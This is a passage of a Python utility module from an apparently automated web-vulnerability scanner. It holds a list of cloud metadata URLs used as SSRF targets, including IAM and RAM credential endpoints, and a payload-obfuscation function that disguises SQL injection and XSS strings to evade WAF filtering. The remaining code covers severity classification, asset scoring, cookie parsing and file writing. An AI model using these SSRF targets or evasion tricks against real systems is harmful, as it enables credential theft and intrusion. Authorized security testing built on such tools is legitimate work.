    ("http://169.254.169.254/latest/meta-data/local-ipv4", "AWS 本地 IP"),
    ("http://169.254.169.254/latest/meta-data/public-ipv4", "AWS 公网 IP"),
    ("http://169.254.169.254/latest/meta-data/hostname", "AWS 主机名"),
    ("http://169.254.169.254/latest/dynamic/instance-identity/", "AWS 实例身份"),
    # GCP
    ("http://metadata.google.internal/computeMetadata/v1/", "GCP 元数据"),
    ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/", "GCP 服务账号"),
    # Azure
    ("http://169.254.169.254/metadata/instance?api-version=2017-08-01", "Azure 元数据"),
    ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure 元数据(v2021)"),
    # The original list only accepted IMDS ⇒ this attack surface is completely missing. The Guardian will verify that the sandbox exit consistently rejects with other entries.
    ("http://168.63.129.16/", "Azure WireServer 主机插件"),
    ("http://169.254.170.2/v2/credentials", "ECS task IAM 凭证(v2)"),
    ("http://169.254.170.2/v2/metadata", "ECS task 元数据(v2)"),
    ("http://100.100.100.200/latest/meta-data/", "阿里云 ECS 元数据"),
    ("http://100.100.100.200/latest/meta-data/ram/security-credentials/", "阿里云 RAM 凭证"),
    ("http://169.254.169.254/metadata/", "云元数据(通用)"),
    ("http://169.254.169.254/metadata/v1/", "腾讯云/通用元数据"),
    # OpenStack
    ("http://169.254.169.254/openstack/latest/meta_data.json", "OpenStack 元数据"),
)


def compress_http_response(response_text: str, max_len: int = 1500) -> str:
    if not response_text:
        return ""
    if len(response_text) <= max_len:
        return response_text
    half = max_len // 2
    return response_text[:half] + "\n...[截断]...\n" + response_text[-half:]


def clean_ai_json(text: str) -> str:
    """从 AI 返回文本中提取 JSON - 修复：支持多对象解析"""
    if not text:
        return "{}"

    text = re.sub(r'```json\s*|\s*```', '', text)
    text = re.sub(r'```\s*|\s*```', '', text)

    try:
        json.loads(text)
        return text
    except (json.JSONDecodeError, RecursionError):
        audit_suppressed()

    fixed = re.sub(r"'([^']+)':", r'"\1":', text)
    fixed = re.sub(r',\s*}', '}', fixed)
    fixed = re.sub(r',\s*]', ']', fixed)
    fixed = fixed.strip().lstrip('\ufeff')

    start_idx = -1
    for i, ch in enumerate(fixed):
        if ch in '{[':
            start_idx = i
            break

    if start_idx == -1:
        return "{}"

    subset = fixed[start_idx:].strip()

    decoder = json.JSONDecoder()
    try:
        obj, end_idx = decoder.raw_decode(subset)
        return json.dumps(obj, ensure_ascii=False)
    except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
        audit_suppressed()

    match = re.search(r'\{[^{}]*(?:\{[^{}]*\}[^{}]*)*\}', subset, re.DOTALL)
    if match:
        try:
            obj = json.loads(match.group())
            return json.dumps(obj, ensure_ascii=False)
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            audit_suppressed()

    match = re.search(r'\[[^\[\]]*(?:\[[^\[\]]*\][^\[\]]*)*\]', subset, re.DOTALL)
    if match:
        try:
            obj = json.loads(match.group())
            return json.dumps(obj, ensure_ascii=False)
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            audit_suppressed()

    return "{}"


def obfuscate_payload(payload: str, level: int = 1) -> str:
    if not payload or len(payload) < 3:
        return payload

    result = payload
    rand = random.random

    # Important: This function must output the "original characters" and must not perform any percentage encoding.
    # 500 + SQLite error. Therefore, only semantic-level obfuscation is done here, and encoding is handed over to the transport layer and done only once.
    if rand() > 0.2:
        choices = ['/**/', '\n', '\r', '\t', '/*!*/', '/*!50000*/']
        result = result.replace(' ', random.choice(choices))

    if rand() > 0.3:
        chars = []
        for c in result:
            if c.isalpha() and rand() > 0.4:
                chars.append(c.upper() if rand() > 0.5 else c.lower())
            else:
                chars.append(c)
        result = ''.join(chars)

    if rand() > 0.5:
        result = result.replace('OR', '||')
        result = result.replace('AND', '&&')
        result = result.replace('<script>', '<scr<script>ipt>')

    return result


# ============================================================
# ============================================================
#   SID=abc; Expires=Wed, 21 Oct 2026 07:28:00 GMT; Path=/; Secure; HttpOnly
#
_COOKIE_ATTR_NAMES = frozenset({
    "expires", "max-age", "domain", "path", "secure", "httponly",
    "samesite", "priority", "partitioned", "samesitenone",
})
_COOKIE_NAME_RE = re.compile(r"^[!#$%&'*+\-.^_`|~0-9A-Za-z]+$")


def _looks_like_cookie_start(chunk: str) -> bool:
    """该片段是否可以开启一条新 cookie（`name=value` 形态，且 name 不是属性名）。"""
    head = chunk.split("=", 1)[0].strip() if "=" in chunk else ""
    if not head or not _COOKIE_NAME_RE.match(head):
        return False
    return head.lower() not in _COOKIE_ATTR_NAMES


def parse_set_cookie_header(header_value: str) -> List[str]:
    """把 `Set-Cookie` 头解析成**逐条** cookie 字符串（保留原始属性文本）。

    多 cookie 合并进同一个头（HTTP/2 或部分中间件会这样）时也能正确切分。
    刻意不返回 `{name: value}` 字典：调用方需要判断 `Secure`/`HttpOnly`/`SameSite`
    这些**属性**是否存在，字典会把它们丢掉。
    """
    text = str(header_value or "")
    if not text.strip():
        return []
    cookies: List[str] = []
    current: List[str] = []
    for chunk in text.split(","):
        if _looks_like_cookie_start(chunk):
            if current:
                cookies.append(",".join(current).strip())
            current = [chunk]
        elif current:
            current.append(chunk)
    if current:
        cookies.append(",".join(current).strip())
    return [c for c in cookies if "=" in c]


def load_cookie_file(cookie_path: str) -> Dict[str, str]:
    cookies = {}
    try:
        with open(cookie_path, 'r', encoding='utf-8') as f:
            for line in f:
                line = line.strip()
                if '=' in line:
                    k, v = line.split('=', 1)
                    cookies[k.strip()] = v.strip()
    except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
        audit_suppressed()
    return cookies


def classify_severity(vuln_type: str, evidence: str = "", payload: str = "") -> str:
    vuln_lower = vuln_type.lower()
    evidence_lower = evidence.lower()

    critical_keywords = ['rce', '命令执行', '代码执行', '命令注入', 'cmdi', 'sql注入', 'sqli', '认证绕过', 'auth bypass', 'log4shell', 'jndi', '反序列化', 'deserialization', '权限提升', '越权', '越权访问', '权限绕过']
    if any(kw in vuln_lower or kw in evidence_lower for kw in critical_keywords):
        return "Critical"

    high_keywords = ['xss', '跨站脚本', 'ssrf', '敏感文件', 'file read', 'idor', '目录遍历', 'path traversal', '文件读取', 'git配置泄露', 'phpinfo', 'nginx状态']
    if any(kw in vuln_lower or kw in evidence_lower for kw in high_keywords):
        return "High"

    medium_keywords = ['csrf', 'open redirect', '开放重定向', '信息泄露', 'info leak', '缓存', 'csp', '安全头', 'security header', 'nosql', 'graphql注入', '参数污染', 'parameter pollution', '默认凭证', '文件上传', 'upload', 'cors']
    if any(kw in vuln_lower or kw in evidence_lower for kw in medium_keywords):
        return "Medium"

    info_keywords = ['graphql endpoint', 'graphiql', 'playground', 'jwt parse', '信息', 'info', 'endpoint', 'swagger', 'openapi', 'api-docs', 'graphql']
    if any(kw in vuln_lower or kw in evidence_lower for kw in info_keywords):
        return "Info"

    return "Low"


@lru_cache(maxsize=settings.lru_cache_maxsize)
def score_asset_value_cached(
    url: str,
    status: int,
    content_type: str,
    content_length: int,
    tech_tuple: tuple = (),
    headers_tuple: tuple = ()
) -> int:
    score = 0

    if 200 <= status < 300:
        score += 20
    elif status in (401, 403):
        score += 15
    elif status == 404:
        score += 5
    else:
        score += 10

    if headers_tuple:
        headers = dict(headers_tuple)
        if headers.get('X-Powered-By') or headers.get('Server'):
            score += 8
        if headers.get('Set-Cookie'):
            score += 7

    keywords = ['api', 'admin', 'login', 'upload', 'dashboard', 'console',
                'config', 'system', 'gateway', 'portal', 'docs', 'swagger',
                'graphql', 'wp-admin', 'manage', 'panel', 'cpanel', 'git',
                'jenkins', 'grafana', 'prometheus', 'metrics', 'actuator']
    url_lower = url.lower()
    keyword_score = sum(15 if kw in url_lower else 0 for kw in keywords)
    score += min(25, keyword_score)

    if tech_tuple:
        score += min(15, len(tech_tuple) * 3)

    if '?' in url and '=' in url:
        score += 10
    if url.count('/') >= 4:
        score += 5

    if 2000 <= content_length <= 50000:
        score += 10
    elif 500 < content_length < 2000:
        score += 6
    elif content_length > 50000:
        score += 4
    elif content_length < 200:
        score += 2

    return min(100, score)


def score_asset_value(url, status=200, content_type='', content_length=0, tech_stack=None, headers=None):
    tech_tuple = tuple(tech_stack) if tech_stack else ()
    headers_tuple = tuple(sorted(headers.items())) if headers else ()
    return score_asset_value_cached(url, status, content_type, content_length, tech_tuple, headers_tuple)


# ============================================================
# ============================================================
def atomic_write_text(path, text: str, encoding: str = "utf-8") -> str:
    """原子写文本：先写同目录唯一名 `.tmp`，再 `os.replace` 覆盖目标。

    为什么必须有（本项目已实测踩坑）：裸 `open(path, "w")` 会**立即截断**目标
    文件、再增量写，中途异常 / 中断 / 磁盘满 ⇒ 目标位置留**半截文件**。而消费方
    （扫描主报告 → `detect_regression` / `failure_rootcause_audit` / `engine_audit` /
    `run_code_audit` 一律 `glob("report_*.json")` + mtime 排序取最新）**无法分辨**
    "半截" 与 "完整" ⇒ 会把坏文件当成最新报告选中，故障延迟到下游解析时才炸、
    且看不出是写入截断。范本：`ai/orchestration/bandit.py::save_state`、`_atomic_write_json`。

    - tmp 名带 PID：并发写同一文件时不抢同一 tmp，避免 Windows 上 `os.replace`
      前 tmp 被他人占用导致 `WinError 32`（与 `_atomic_write_json` 同约束）。
    - `flush` + `fsync`：确保数据真正落盘后再 replace（否则 replace 出来的可能
      仍是空文件——这正是"原子但丢数据"的假修复）。
    - 失败路径清 tmp 后**原样抛出**：写不出主产物必须让上层看见，绝不静默降级。
    """
    p = Path(path)
    tmp = p.with_name(f"{p.name}.{os.getpid()}.tmp")
    ok = False
    try:
        with open(tmp, "w", encoding=encoding) as fh:
            fh.write(text)
            fh.flush()
            os.fsync(fh.fileno())
        os.replace(str(tmp), str(p))
        ok = True
    finally:
        if not ok:
            try:
                tmp.unlink(missing_ok=True)
            except Exception:  # noqa: BLE001 - Noqa: BLE001 - Failing to clear tmp must not mask the original exception
                pass
    return str(p)


# ============================================================
# ============================================================
__all__ = [
    'async_get', 'async_post', 'async_put', 'async_delete', 'async_options',
    'sync_get', 'sync_post',
    'run_cmd_async',
    'get_tool_path', 'tool_exists',
    'resolve_hostnames',
    'detect_waf',
    'generate_mutated_requests',
    'build_attack_url', 'urlencode_payload',
    'limit_response_size', 'compress_http_response', 'clean_ai_json',
    'redact_secrets', 'REDACT_MASK',
    'obfuscate_payload', 'load_cookie_file', 'parse_set_cookie_header',
    'classify_severity',
    'score_asset_value',
    'get_shared_session', 'close_shared_session', 'shared_session_lease',
    'validate_safe_filename_fragment', 'kill_subprocess_on_timeout',
    'register_session', 'close_all_registered_sessions',
    'atomic_write_text',
    'mark_http_archive_candidate',
    'scrub_provider_terms',
]
